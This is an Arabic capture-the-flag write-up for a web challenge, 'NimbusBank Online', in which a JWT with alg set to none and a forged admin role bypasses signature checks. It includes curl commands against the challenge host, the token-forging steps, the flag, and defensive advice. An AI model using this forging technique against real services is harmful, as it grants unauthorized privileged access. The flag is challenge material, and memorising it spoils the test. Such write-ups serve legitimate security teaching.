# NimbusBank Online — JWT

| التصنيف | الصعوبة | النقاط | الهدف | العلم |
|---|---|:---:|---|---|
| Web | صعب | 300 | http://18.185.109.103:8006/ | `MOI{jwt_4lg_n0n3_m4k3s_y0u_4dm1n}` |

## وصف التحدي
بوابة مصرفية («NimbusBank Online») بحساب تجريبي معلن على صفحة الدخول:
`bob / Passw0rd!`. بعد الدخول يحصل المستخدم على كوكي جلسة `session` وهو **JWT**،
ولوحة العمليات `/admin` محجوزة لدور `admin` وتردّ `403` على العميل العادي.

## الفكرة
التوكِن الأصلي:
```
header  = {"alg":"HS256","typ":"JWT"}
payload = {"sub":"bob","role":"customer"}
```
الخادم موقّع بـHS256 لكنه **يقبل أيضًا `alg:"none"`** (توكِن بلا توقيع). هذه ثغرة تنفيذ
JWT كلاسيكية: عند `alg=none` يتخطّى التحقّق من التوقيع، فيمكن تزوير الحمولة بحرّية.
نغيّر `role` إلى `admin` ونحذف التوقيع.

## خطوات الحل

1. سجّل الدخول والتقط كوكي الجلسة:
   ```bash
   curl -s -i -d 'username=bob&password=Passw0rd!' \
        http://18.185.109.103:8006/login | grep -i set-cookie
   # session=eyJhbGciOiJIUzI1NiI...  (role=customer)
   ```

2. زوّر توكِن `alg=none` بدور admin (بدون توقيع، ينتهي بنقطة):
   ```
   header  = base64url({"alg":"none","typ":"JWT"})
   payload = base64url({"sub":"bob","role":"admin"})
   token   = header "." payload "."
   ```

3. استخدم التوكِن المزوَّر للوصول للوحة العمليات:
   ```bash
   curl -s -H "Cookie: session=<forged>" http://18.185.109.103:8006/admin \
        | grep -oE 'MOI\{[^}]*\}'
   # MOI{jwt_4lg_n0n3_m4k3s_y0u_4dm1n}
   ```

سكربت `solve.py` ينفّذ الخطوات كلها آليًّا (يسجّل الدخول، يزوّر التوكِن، يقرأ العلم).
الردّ يؤكّد: «signed in as bob (role: admin)» ثم «Vault release token: MOI{...}».

## العلم
```
MOI{jwt_4lg_n0n3_m4k3s_y0u_4dm1n}
```

## ملاحظة دفاعية
- ثبّت الخوارزميات المسموحة صراحةً (`algorithms=["HS256"]`) وارفض `none` دائمًا.
- لا تثق بحقل `alg` القادم من العميل؛ استخدم مكتبات JWT حديثة تتحقّق من التوقيع إلزاميًّا،
  وافصل مفاتيح التوقيع، وأضف تحقّقًا من الصلاحيات على الخادم (لا الاكتفاء بدور داخل التوكِن).
